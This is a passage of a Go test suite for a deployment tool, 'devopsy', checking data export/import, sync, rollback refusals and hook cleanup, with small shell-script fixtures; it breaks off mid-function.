// --import extracts each entry in a container that mounts that entry
// alone, as a restore does. So the same data moved by --export and
// --import is no reason to refuse: the tar devopsy's own export made of
// it must import.
func TestImportAppAbsoluteLink(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	if err := os.Symlink("/app/storage/file.txt", filepath.Join(s.mnt("prod"), "storage", "latest")); err != nil {
		t.Fatal(err)
	}
	out, errs, code := s.runIO(nil, nil, "@prod", "--export", "app")
	if code != 0 {
		t.Fatalf("@prod --export app (%d):\n%s", code, errs)
	}
	_, errs, code = s.runIO(nil, out, "@dev", "--import", "app", "--yes")
	if l, _ := os.Readlink(filepath.Join(s.mnt("dev"), "storage", "latest")); code != 0 || l != "/app/storage/file.txt" {
		t.Errorf("prod's storage, with a link the app wrote to where it sees its data, into dev (%d), the link %q:\n%s", code, l, errs)
	}
}

// --export lists each entry's files with find, the entries its starting
// points (cd /x && find "$@" ...), and a snapshot's tar names its entry
// the same way (find "$2"): GNU find takes a first argument that is ! or
// ( as the start of its expression, not a path, so an entry named ! made
// find fail on the entries after it, or, alone, negate the types test
// over the current directory and list nothing: the export wrote a tar
// without the entry's files (review). Refused where labels are read, as
// a leading dash is, before anything stops.
func TestExportEntryNamedBang(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/!\n", 0o644)
	write(t, filepath.Join(s.mnt("prod"), "!", "f"), "bang\n", 0o644)
	s.logs()
	_, errs, code := s.runIO(nil, nil, "@prod", "--export", "app")
	if code == 0 || !strings.Contains(errs, "./mnt/!: an entry of mnt a copy carries cannot have whitespace in its name, start with a dash or be ! or (: rename it") {
		t.Errorf("an export of app, whose entries are ! and storage (%d):\n%s", code, errs)
	}
	if docker, _ := s.logs(); strings.Contains(docker, " stop ") {
		t.Errorf("a refused export stopped something:\n%s", docker)
	}
}

// An app's data may hold a FIFO (a mail spool's public/pickup): a sync
// skips it (--no-D) and a snapshot's tar leaves it out (find -type f -o
// -type d -o -type l), while an --import refuses one (errMember). The
// tar devopsy's own --export makes of that data must import all the
// same: the export leaves out what no copy carries, as the others do.
func TestImportExportWithFIFO(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	if err := syscall.Mkfifo(filepath.Join(s.mnt("prod"), "storage", "pickup"), 0o622); err != nil {
		t.Fatal(err)
	}
	out, errs, code := s.runIO(nil, nil, "@prod", "--export", "app")
	if code != 0 {
		t.Fatalf("@prod --export app (%d):\n%s", code, errs)
	}
	_, errs, code = s.runIO(nil, out, "@dev", "--import", "app", "--yes")
	if code != 0 || readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")) != "from prod\n" {
		t.Errorf("prod's storage, with a FIFO in it, into dev (%d):\n%s", code, errs)
	}
}

// An app's data may hold two names of one inode: a hard link to a
// symbolic link (storage/b to storage/a, which Linux makes with link(2)
// on a link), or a file hard-linked across two entries (cache/dup to
// storage/file.txt). --export ran GNU tar over find's list without
// --hard-dereference, so the second name came out as a hard link
// member, which an --import refused: a hard link to a link, and one that
// links into another entry (tarLinks.check, tarMember). A snapshot's tar
// takes --hard-dereference for that reason, and a sync's rsync without
// -H copies them as files: the tar devopsy's own --export makes of that
// data must import all the same, as TestImportExportWithFIFO says of a
// FIFO. (macOS's link follows the symbolic link, so only the second
// case arises there, and the fake's cp keeps no hard links: Linux shows
// it.)
func TestImportExportHardLinks(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.labels("FAKE_APP_MOUNT2=/cache")
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	storage := filepath.Join(s.mnt("prod"), "storage")
	if err := os.Symlink("file.txt", filepath.Join(storage, "a")); err != nil {
		t.Fatal(err)
	}
	if err := os.Link(filepath.Join(storage, "a"), filepath.Join(storage, "b")); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(s.mnt("prod"), "cache"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Link(filepath.Join(storage, "file.txt"), filepath.Join(s.mnt("prod"), "cache", "dup")); err != nil {
		t.Fatal(err)
	}
	out, errs, code := s.runIO(nil, nil, "@prod", "--export", "app")
	if code != 0 {
		t.Fatalf("@prod --export app (%d):\n%s", code, errs)
	}
	_, errs, code = s.runIO(nil, out, "@dev", "--import", "app", "--yes")
	dev := s.mnt("dev")
	// storage/b as prod has it: a link on Linux, its target's copy on
	// macOS.
	want := "file.txt"
	if fi, err := os.Lstat(filepath.Join(storage, "b")); err == nil && fi.Mode()&os.ModeSymlink == 0 {
		want = ""
	}
	if l, _ := os.Readlink(filepath.Join(dev, "storage", "b")); code != 0 || readString(filepath.Join(dev, "storage", "file.txt")) != "from prod\n" || readString(filepath.Join(dev, "cache", "dup")) != "from prod\n" || l != want {
		t.Errorf("prod's storage and cache, with a hard link to a link and one across the entries, into dev (%d), storage/b %q:\n%s", code, l, errs)
	}
}

// A database's files may have holes (pages it punched out): a sync
// keeps them (rsync --sparse) and so does a snapshot's tar (--sparse:
// "a database's punched pages came back as zeros, more disk than the
// data took"). An --export of the same data writes each hole as zeros,
// so the stream, the import's spool and the file it extracts take the
// file's whole size: --export then --import must keep holes holes too.
func TestExportImportKeepsHoles(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	const size = 64 << 20
	f, err := os.Create(filepath.Join(s.mnt("prod"), "storage", "ibdata"))
	if err != nil {
		t.Fatal(err)
	}
	if _, err := f.WriteAt([]byte("page\n"), size-5); err != nil {
		t.Fatal(err)
	}
	f.Close()
	var st syscall.Stat_t
	if err := syscall.Stat(f.Name(), &st); err != nil || st.Blocks*512 >= size/8 {
		t.Skipf("no holes on this filesystem (%v, %d blocks)", err, st.Blocks)
	}
	if v, _ := exec.Command("tar", "--version").Output(); !strings.Contains(string(v), "GNU") {
		t.Skip("the fake's tar is no GNU tar, which keeps holes (--sparse)")
	}
	out, errs, code := s.runIO(nil, nil, "@prod", "--export", "app")
	if code != 0 {
		t.Fatalf("@prod --export app (%d):\n%s", code, errs)
	}
	if len(out) >= size/8 {
		t.Errorf("--export of a %d-byte file with %d bytes of data wrote %d bytes: its hole as zeros", size, st.Blocks*512, len(out))
	}
	_, errs, code = s.runIO(nil, out, "@dev", "--import", "app", "--yes")
	var dst syscall.Stat_t
	if err := syscall.Stat(filepath.Join(s.mnt("dev"), "storage", "ibdata"), &dst); code != 0 || err != nil || dst.Size != size || dst.Blocks*512 >= size/8 {
		t.Errorf("the import of it (%d, %v): %d bytes on disk for %d:\n%s", code, err, dst.Blocks*512, dst.Size, errs)
	}
}

// settleStops takes every unmarked stop line of the record for a leftover
// of an operation killed outright, and --export on a target runs it
// first. A custom service's export hook that itself runs devopsy --export
// of another service (the hooks are the project's: devopsy counts on
// one running devopsy --export) runs it inside the outer export, which
// holds the locks and has its own stops recorded: the inner export's
// settle starts them, in the middle of the outer copy, so the dump is
// taken from a database devopsy had stopped for it and started again
// behind its back. The same holds for a sync's push whose export hook
// does so (its stops are recorded alike).
func TestNestedExportKeepsOuterStops(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_APP=stream\nFAKE_DB=mnt+always\n", 0o644)
	s.releaseProd(nil)
	// app's export dumps through devopsy --export of db, then checks db
	// is still stopped, as the outer export left it (DEVOPSY_DATA_STOP).
	write(t, filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "capabilities", "data", "export"),
		"#!/bin/sh\ndevopsy --export db >/dev/null || { echo \"inner export failed\" >&2; exit 1; }\n"+
			"grep -qx db \"$DOCKER_LOG.stopped.$COMPOSE_PROJECT_NAME\" || echo \"db ran during the export of app\" >&2\necho dump\n", 0o755)
	s.logs()
	out, errs, code := s.runIO(nil, nil, "@prod", "--export", "app")
	docker, _ := s.logs()
	if code != 0 || string(out) != "dump\n" || !strings.Contains(errs, "stopping db (always)") {
		t.Fatalf("the export of app with db stopped around it (%d) %q:\n%s", code, out, errs)
	}
	if strings.Contains(errs, "db ran during the export of app") {
		t.Errorf("the inner export started what the outer stopped:\n%s\n%s", errs, docker)
	}
}

// A rollback below the data's version is refused before its before and
// prepare steps run (img rollback-target, leniently): exit 3, the remote
// before step's marker never written, nothing changed. Its local before
// steps run first, before the server is asked (accepted, as releases
// accept for marks: no session of its own).
func TestRollbackRefusedBeforeSteps(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	marker := s.log + ".before-marker"
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {rollback: {before: [remote: mark], run: deploy}}\n", 0o644)
	write(t, filepath.Join(s.dot, "commands", "mark"), "#!/bin/sh\n## Description: leaves a marker\ntouch "+marker+"\n", 0o755)
	s.releaseProd([]string{"FAKE_DB_VERSION=11"})
	first := s.current("prod")
	s.releaseProd([]string{"FAKE_DB_VERSION=12"})
	second := s.current("prod")
	// db ran at 12 on its data (img ran, which the fakes' containers do
	// not make).
	write(t, filepath.Join(s.root, "shop", "prod", images.HistoryFile), "1\tdb\tran\tshop-prod-db\tsha256:a\t\t11\t\n2\tdb\tran\tshop-prod-db\tsha256:b\t\t12\t\n", 0o644)
	out, code := s.run([]string{"FAKE_DB_VERSION=11"}, "@prod", "--rollback")
	if code != 1 || s.current("prod") != second || fileExists(marker) || !strings.Contains(out, "the rollback to "+filepath.Base(first)) || !strings.Contains(out, "devopsy.data.version=11 is lower than its data's version, 12") {
		t.Errorf("a rollback below the data's version (%d), current %q (want %q), marker %v:\n%s", code, s.current("prod"), second, fileExists(marker), out)
	}
	// Accepted, it goes, its before step first.
	out, code = s.run([]string{"FAKE_DB_VERSION=11"}, "@prod", "--rollback", "--accept-image", "db")
	if code != 0 || s.current("prod") != first || !fileExists(marker) {
		t.Errorf("the rollback accepted (%d), current %q (want %q), marker %v:\n%s", code, s.current("prod"), first, fileExists(marker), out)
	}
}

// The server's devopsy refusing a release by the image rule (img check, a data version lower
// than its data's) proves its lines like every other line it says in the session: the refusal,
// its details and its fixes are devopsy's own in the session's log ('=' after the time), as the
// lines around them are, and at a terminal they show under devopsy@one:.
func TestImageRuleRefusalArrivesProven(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd([]string{"FAKE_DB_VERSION=12"})
	write(t, filepath.Join(s.root, "shop", "prod", images.HistoryFile), "1\tdb\tran\tshop-prod-db\tsha256:b\t\t12\t\n", 0o644)
	first := s.current("prod")
	out, code := s.run([]string{"FAKE_DB_VERSION=11"}, "@prod", "--release")
	if code == 0 || s.current("prod") != first || !strings.Contains(out, "devopsy.data.version=11 is lower than its data's version, 12") {
		t.Fatalf("a release below its data's version not refused (%d):\n%s", code, out)
	}
	// The refused release keeps its log beside it.
	logs, _ := filepath.Glob(filepath.Join(s.root, "shop", "prod", "releases", "*", remote.LogFile))
	var log string
	for _, l := range logs {
		if !strings.HasPrefix(l, filepath.Join(s.root, "shop", "prod", first)+"/") {
			log = readString(l)
		}
	}
	at := regexp.MustCompile(`(?m)^[0-9-]{10} [0-9:]{8}([ =])(devopsy: .*)$`)
	saw := 0
	for _, m := range at.FindAllStringSubmatch(log, -1) {
		if !strings.Contains(m[2], "would run its data on an image its version does not allow") && !strings.Contains(m[2], "is lower than its data's version") {
			continue
		}
		saw++
		if m[1] != "=" {
			t.Errorf("the server's devopsy's line %q logged as another program's", m[2])
		}
	}
	if saw != 2 {
		t.Errorf("the refusal's lines not in the release's log (%d):\n%s", saw, log)
	}
}

// A sync's daemon is asked for its modules through a pipe filled before docker exec starts:
// written by devopsy after it, to one that ended first, the write raised SIGPIPE, which the
// push takes for its session's end, and cut syncs at random under load.
func TestDaemonListingFilledFirst(t *testing.T) {
	t.Parallel()
	c, err := daemonListing(t.Context(), "cid123")
	if err != nil {
		t.Fatal(err)
	}
	f, ok := c.Stdin.(*os.File)
	if !ok {
		t.Fatalf("its stdin is %T, written by devopsy after the start", c.Stdin)
	}
	defer f.Close()
	b := make([]byte, 64)
	if n, _ := f.Read(b); string(b[:n]) != "@RSYNCD: 31.0\n\n" {
		t.Errorf("its request: %q", b[:n])
	}
}

// A copy writes only what both sides' labels name, on one server or across two: an entry the
// child's release does not mount (a branch cut before the parent's mount, a variable of its
// own) is skipped with a word, before anything stops, and the rest is copied; across servers
// the child's receive refuses what its labels do not name, past the stop.
func TestSyncSkipsAnEntryTheChildDoesNotName(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("the child's first release (%d):\n%s", code, out)
	}
	s.logs()
	// The child's app mounts mnt/other, the parent's mnt/storage: the parent copies db and
	// storage, and the child's labels name db and other.
	write(t, s.log+".shop-dev", "FAKE_APP_MOUNT=/other\n", 0o644)
	for _, env := range [][]string{nil, {"DEVOPSY_SERVER_PROD=devopsy@one", "SSH_AUTH_SOCK=/tmp/agent.sock"}} {
		addr := "@dev"
		if env != nil {
			addr = "@devopsy@two:dev"
		}
		rows := "rows of " + addr + "\n"
		write(t, filepath.Join(s.mnt("prod"), "db", "ibdata"), rows, 0o644)
		out, code := s.run(env, addr, "--sync", "--yes")
		docker, _ := s.logs()
		if code != 0 || !strings.Contains(out, "mnt/storage not copied: the child's labels name no such entry") || readString(filepath.Join(s.mnt("dev"), "db", "ibdata")) != rows {
			t.Errorf("%s (%d):\n%s\n%s", addr, code, out, docker)
		}
		if strings.Contains(docker, "storage") && strings.Contains(docker, "rsync") && strings.Contains(docker, "/storage/") {
			t.Errorf("%s: mnt/storage copied:\n%s", addr, docker)
		}
	}
}

// An entry the child has as another kind than the parent's (a file where the parent's is a
// directory: Docker made one for a bind mount, say) is refused before anything stops, on
// either path, as a copy would fail there past the entries before it; a reset wipes the
// child's entries first, so it starts the child over whichever entry it is.
func TestSyncEntryOfAnotherKind(t *testing.T) {
	t.Parallel()
	for _, entry := range []string{"storage", "db"} {
		t.Run(entry, func(t *testing.T) {
			t.Parallel()
			s := newSyncSetup(t)
			s.releaseProd(nil)
			if out, code := s.run(nil, "@dev", "--release"); code != 0 {
				t.Fatalf("the child's first release (%d):\n%s", code, out)
			}
			s.logs()
			// The child's entry is a file, the parent's a directory.
			if err := os.RemoveAll(filepath.Join(s.mnt("dev"), entry)); err != nil {
				t.Fatal(err)
			}
			write(t, filepath.Join(s.mnt("dev"), entry), "a file\n", 0o644)
			across := []string{"DEVOPSY_SERVER_PROD=devopsy@one", "SSH_AUTH_SOCK=/tmp/agent.sock"}
			for _, env := range [][]string{nil, across} {
				addr := "@dev"
				if env != nil {
					addr = "@devopsy@two:dev"
				}
				out, code := s.run(env, addr, "--sync", "--yes")
				docker, _ := s.logs()
				if code == 0 || !strings.Contains(out, "the child's mnt/"+entry+" is a file and the parent's a directory") || parentChanged(docker) || fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
					t.Errorf("%s, a sync (%d):\n%s\n%s", addr, code, out, docker)
				}
			}
			out, code := s.run(across, "@devopsy@two:dev", "--reset", "--yes")
			if code != 0 {
				t.Errorf("a reset over mnt/%s of another kind (%d):\n%s", entry, code, out)
			}
		})
	}
}

// TestCopiesServiceVolumeNotCopied keeps a marked child's volume that
// the parent copies under no key a missing piece of the copy, said by
// the refusal, whether the parent copies no volume at all or only
// others: nothing is indexed by a key it lacks, nor is another volume
// looked up in its place.
func TestCopiesServiceVolumeNotCopied(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, "mnt", "db"), 0o755); err != nil {
		t.Fatal(err)
	}
	for name, vols := range map[string][]cli.Volume{
		"no volume":   nil,
		"another one": {{Key: "cache", Name: "shop-prod_cache"}},
	} {
		services := []cli.SyncService{{Name: "db", HasData: true, Copy: cli.CopyVolumes, Dirs: []string{"db"}, Volumes: vols}}
		missing, ok := copiesService(t.Context(), dir, services, nil, "db", nil, []string{"dbdata"})
		if ok || !slices.Equal(missing, []string{"the volume dbdata"}) {
			t.Errorf("%s copied: the child's dbdata (%v), missing %q", name, ok, missing)
		}
	}
}

// A sync whose copy completed and whose landing then finds the server's images held has
// changed the child (its data the parent's, its mark written, its services down): it exits 1,
// a failure past a change, never remote.LockGaveUpExit, which says nothing changed.
func TestSyncLandingHeldIsNoLockGiveUp(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	dev := filepath.Join(s.root, "shop", "dev")
	// The server's images held from the copy's first write on: the shared take of the image
	// lock (fd 8) fails once the holder took the sync's record, at once, with no wait.
	shared := filepath.Join(filepath.Dir(s.root), "bin")
	bin := filepath.Join(t.TempDir(), "bin")
	write(t, filepath.Join(bin, "flock"), "#!/bin/sh\ncase \"$*\" in *\"-s 8\") [ ! -e "+remote.Quote(filepath.Join(dev, remote.SyncTakenFile))+" ] || exit 1 ;; esac\nexec "+filepath.Join(shared, "flock")+" \"$@\"\n", 0o755)
	out, code := s.run([]string{"PATH=" + bin + ":" + shared + ":/usr/bin:/bin"}, "@dev", "--sync", "--yes")
	if !strings.Contains(out, "the copy is complete, but the server's images stayed held") {
		t.Fatalf("the sync's landing was not held (%d):\n%s", code, out)
	}
	if mc := remote.ParseMark(readString(filepath.Join(dev, remote.SyncIncompleteFile))).Code; mc != remote.IncompleteFinish {
		t.Fatalf("the mark: %q", readString(filepath.Join(dev, remote.SyncIncompleteFile)))
	}
	if code == remote.LockGaveUpExit {
		t.Errorf("a sync that copied the data and marked the child exits %d, the code the docs give for nothing changed:\n%s", code, out)
	}
}

// A devopsy running a data hook ends within writersWait of its SIGTERM, whatever the hook
// does with the signal: endWriters gives a sync's import that long before it kills it
// outright, and a devopsy killed there ends nothing of its hook's and restores nothing.
func TestHookEndsWithinWritersWait(t *testing.T) {
	t.Parallel()
	if _, err := os.Stat("/proc/self/stat"); err != nil {
		t.Skip("no /proc: a group's zombies count, which is not what this checks")
	}
	s := newImportSetup(t)
	ready := filepath.Join(s.tmp, "ready")
	write(t, filepath.Join(s.dot, "capabilities", "data", "export"), "#!/bin/sh\n"+testfile.Waits+"trap '' TERM\necho $$ >"+ready+".tmp\nmv "+ready+".tmp "+ready+"\nwaitEnd "+s.tmp+"\n", 0o755)
	cmd := exec.Command(binary, "--export", "db")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.syncSetup.env...), "FAKE_DB=stream")
	var errs bytes.Buffer
	cmd.Stdout, cmd.Stderr = io.Discard, &errs
	cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}
	cmd.WaitDelay = time.Second
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	done := make(chan struct{})
	go func() { _ = cmd.Wait(); close(done) }()
	t.Cleanup(func() {
		_ = cmd.Process.Kill()
		if pgid, err := strconv.Atoi(strings.TrimSpace(readString(ready))); err == nil {
			_ = syscall.Kill(-pgid, syscall.SIGKILL)
		}
	})
	waitFile(t, ready, "the hook", startWait, errs.String)
	begin := time.Now()
	if err := cmd.Process.Signal(syscall.SIGTERM); err != nil {
		t.Fatal(err)
	}
	select {
	case <-done:
	case <-time.After(writersWait + hookGrace + 10*time.Second):
		t.Fatalf("devopsy never ended:\n%s", errs.String())
	}
	if took := time.Since(begin); took > writersWait {
		t.Errorf("devopsy ended %s after its SIGTERM, past writersWait (%s), when endWriters has killed it:\n%s", took.Round(time.Millisecond), writersWait, errs.String())
	}
}

// A sync cancelled on one server during a stream's import ends what the import's hook left
// in its group, killed past hookGrace when it ignores SIGTERM, and the import removes its
// spool: nothing of a hook writes into a child past its sync.
func TestSyncCutImportEndsHookLeftovers(t *testing.T) {
	t.Parallel()
	if _, err := os.Stat("/proc/self/stat"); err != nil {
		t.Skip("no /proc: a sync's import is signalled only where /proc shows it")
	}
	s := newSyncSetup(t)
	tmp := t.TempDir()
	started, left := filepath.Join(tmp, "started"), filepath.Join(tmp, "left")
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho dump\n", 0o755)
	// The hook ends on SIGTERM; what it put in the background ignores it.
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\n"+
		"sh -c 'trap \"\" TERM; echo $$ >\""+left+".tmp\"; mv \""+left+".tmp\" \""+left+"\"; exec sleep 60' </dev/null >/dev/null 2>&1 &\n"+
		"cat >/dev/null\ntrap 'exit 1' TERM\ntouch \""+started+"\"\nsleep 60 &\nwait\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	s.labels("FAKE_DB=stream")
	defer s.labels("")

	outFile, err := os.CreateTemp(tmp, "out")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(binary, "@dev", "--sync", "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_SSH_DETACH=1")
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	out := func() string { return readString(outFile.Name()) + readString(s.log) }
	waitFile(t, started, "the import", startWait, out)
	waitFile(t, left, "the hook's leftover", startWait, out)
	pid, err := strconv.Atoi(strings.TrimSpace(readString(left)))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = syscall.Kill(pid, syscall.SIGKILL) })
	_ = cmd.Process.Signal(syscall.SIGTERM)
	_ = cmd.Wait()
	cut := time.Now()
	// Gone, or a zombie nothing reaps (a container's init may not).
	alive := func() bool {
		if stat, err := os.ReadFile("/proc/" + strconv.Itoa(pid) + "/stat"); err == nil {
			_, rest, _ := strings.Cut(string(stat), ") ")
			return !strings.HasPrefix(rest, "Z")
		}
		return syscall.Kill(pid, 0) == nil
	}
	spools := func() []string {
		m, _ := filepath.Glob(filepath.Join(s.root, "shop", "dev", ".devopsy-sync.stream.db.*"))
		return m
	}
	for alive() || len(spools()) > 0 {
		if time.Since(cut) > hookGrace+10*time.Second {
			t.Fatalf("%s after the cut: the hook's leftover %d running: %v; spools left: %v\n%s", time.Since(cut).Round(time.Second), pid, alive(), spools(), out())
		}
		time.Sleep(100 * time.Millisecond)
	}
}

// A sync's clone whose directory the door refused (cloneDirReady's report.Said) says the door's
// lines first, as the door said them but its error line a warning, the sync going on, a code for
// the admin among them, before its own warning (report.Logger.Sayf), as the snapshot take's
// fallback does. So does the check of whether the data clones by reflinks before it (reflinks: a
// take's takeCopy, a sync's and an export's cloneCheck), which goes on, reflinks off, the
// directory not made: the door's proven lines, its error line a warning, and a refusal in the
// door's other words (doorWords) as a warning too. An error means the command fails.
//
// Not parallel: it sets PATH and report's default logger.
func TestSyncCloneSaysTheDoorsLines(t *testing.T) {
	if syscall.Access(dockerSocket, 2) == nil {
		t.Skip("this machine's Docker socket is writable: every user here reaches Docker")
	}
	bin, base := t.TempDir(), t.TempDir()
	lines := "devopsy: error: W0014: the server's settings for project users cannot be read, so every project user is refused\ndevopsy: | report W0014 to the server's admin\n"
	write(t, filepath.Join(bin, "said"), lines, 0o644)
	write(t, filepath.Join(bin, "sudo"), "#!/bin/sh\n"+doorSays(filepath.Join(bin, "said"))+"exit 2\n", 0o755)
	t.Setenv("PATH", bin+":/usr/bin:/bin")
	t.Setenv("DOCKER_HOST", "")
	old := report.Default()
	defer report.SetDefault(old)
	var said strings.Builder
	report.SetDefault(report.New(&said, false, 0))
	if _, ok := syncClone(context.Background(), "shop-dev", base, "1", dataSet{mnt: filepath.Join(base, "mnt"), entries: []string{"db"}}); ok {
		t.Fatal("a clone the door refused cloned")
	}
	if !strings.HasPrefix(said.String(), strings.Replace(lines, "devopsy: error: ", "devopsy: warning: ", 1)) {
		t.Errorf("the door's refusal of the clone, said:\n%s", said.String())
	}
	for _, c := range []struct {
		name, sudo, want string
	}{
		{"the door's proven lines", "#!/bin/sh\n" + doorSays(filepath.Join(bin, "said")) + "exit 2\n", strings.Replace(lines, "devopsy: error: ", "devopsy: warning: ", 1)},
		{"the door's other words", "#!/bin/sh\necho 'refused: no such project' >&2\nexit 2\n", "devopsy: warning: the door refused: refused: no such project\n"},
	} {
		write(t, filepath.Join(bin, "sudo"), c.sudo, 0o755)
		said.Reset()
		dir := t.TempDir()
		into := filepath.Join(dir, "clone")
		if reflinks(context.Background(), newContainer("snapshot", "shop-prod", "reflink", remote.TaskSnapshot), into, dataSet{mnt: filepath.Join(dir, "mnt"), entries: []string{"db"}}) {
			t.Fatalf("%s: the data clones by reflinks into a directory the door refused", c.name)
		}
		if fileExists(into) {
			t.Errorf("%s: the refused directory was made", c.name)
		}
		if said.String() != c.want {
			t.Errorf("%s, the reflinks check going on said:\n%s\nwant:\n%s", c.name, said.String(), c.want)
		}
	}
}

// A parent released while a sync waited for it (its data's history moved between the sync's
// preflight and its push) refuses the push before anything is written, and the sync ends on
// that one error, with the sync again as its fix: nothing copied, the child back as it was.
// With no command the session carries (one past its cap), the fix is the sync by the child's
// address the push knows (childHint), never a placeholder. The push script's own refusals
// alike.
func TestSyncParentReleasedMeanwhile(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	history := filepath.Join(s.root, "shop", "prod", images.HistoryFile)
	moved := "printf '%s\\tdb\\tforced\\tx\\tsha256:other\\t\\t\\t\\n' 1 >> " + history
	out, code := s.run([]string{"FAKE_BEFORE_PUSH=" + moved}, "@dev", "--sync", "--yes")
	if code != 1 || strings.Count(out, "devopsy: error: ") != 1 || !strings.Contains(out, "devopsy: error: @devopsy@one:prod's data changed while this sync waited (a release of it, a restore or an import): nothing copied\n") ||
		!strings.Contains(out, "devopsy: | sync again:\ndevopsy: | $ devopsy @dev --sync --yes\n") || fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		t.Errorf("a sync whose parent was released meanwhile (%d):\n%s", code, out)
	}
	long := "UserKnownHostsFile=/dev/null/" + strings.Repeat("x", 2100)
	moved = "printf '%s\\tdb\\tforced\\tx\\tsha256:another\\t\\t\\t\\n' 2 >> " + history
	out, code = s.run([]string{"FAKE_BEFORE_PUSH=" + moved}, "--ssh-option", long, "@dev", "--sync", "--yes")
	if code != 1 || !strings.Contains(out, "devopsy: | sync again:\ndevopsy: | $ devopsy @dev --sync\n") {
		t.Errorf("a sync whose parent was released meanwhile, no command carried (%d):\n%s", code, out)
	}
	// The push's own refusals before anything is written (here a mark the parent got
	// meanwhile) end it on their one error too.
	mark := "printf '%s\\t%s\\tcopy\\t%s\\n' '2026-10-25 00:00:00' x 'the copy was cut' > " + filepath.Join(s.root, "shop", "prod", remote.SyncIncompleteFile)
	out, code = s.run([]string{"FAKE_BEFORE_PUSH=" + mark}, "@dev", "--sync", "--yes")
	if code != 1 || strings.Count(out, "devopsy: error: ") != 1 || !strings.Contains(out, "nothing synced from it") || fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		t.Errorf("a sync whose parent was marked meanwhile (%d):\n%s", code, out)
	}
}

// A --sync or a --reset refused by the holder's img sync-check (a child's data service below
// its parent's data's version) ends on one error, the check's, which says nothing changed.
func TestSyncCheckRefusalSaysOneError(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_DB_VERSION=12\n", 0o644)
	s.releaseProd(nil)
	// db ran at 12 on prod's data (img ran, which the fakes' containers do
	// not make).
	write(t, filepath.Join(s.root, "shop", "prod", images.HistoryFile), "1\tdb\tran\tshop-prod-db\tsha256:b\t\t12\t\n", 0o644)
	write(t, s.log+".shop-dev", "FAKE_DB_VERSION=11\n", 0o644)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	s.logs()
	for _, flag := range []string{"--sync", "--reset"} {
		out, code := s.run(nil, "@dev", flag, "--yes")
		if code == 0 || !strings.Contains(out, "devopsy.data.version=11 is lower than the parent's data's version, 12") {
			t.Fatalf("%s below the parent's data's version (%d):\n%s", flag, code, out)
		}
		if n := strings.Count(out, "devopsy: error: "); n != 1 {
			t.Errorf("%s refused by img sync-check says %d errors, want 1:\n%s", flag, n, out)
		}
	}
}

// A sync whose parent's check refuses (the parent's server lacks what the push needs) ends on
// the check's one error, its outcome after it as info.
func TestSyncParentCheckRefusalSaysOneError(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	old := filepath.Join(filepath.Dir(s.root), "old")
	write(t, filepath.Join(old, "devopsy"), "#!/bin/sh\nif [ \"$1\" = --release-settings ]; then "+binary+" --release-settings | sed 's/ "+remote.ContainerLabelsFeature+" / /'; exit; fi\nexec "+binary+" \"$@\"\n", 0o755)
	var env []string
	for _, kv := range s.env {
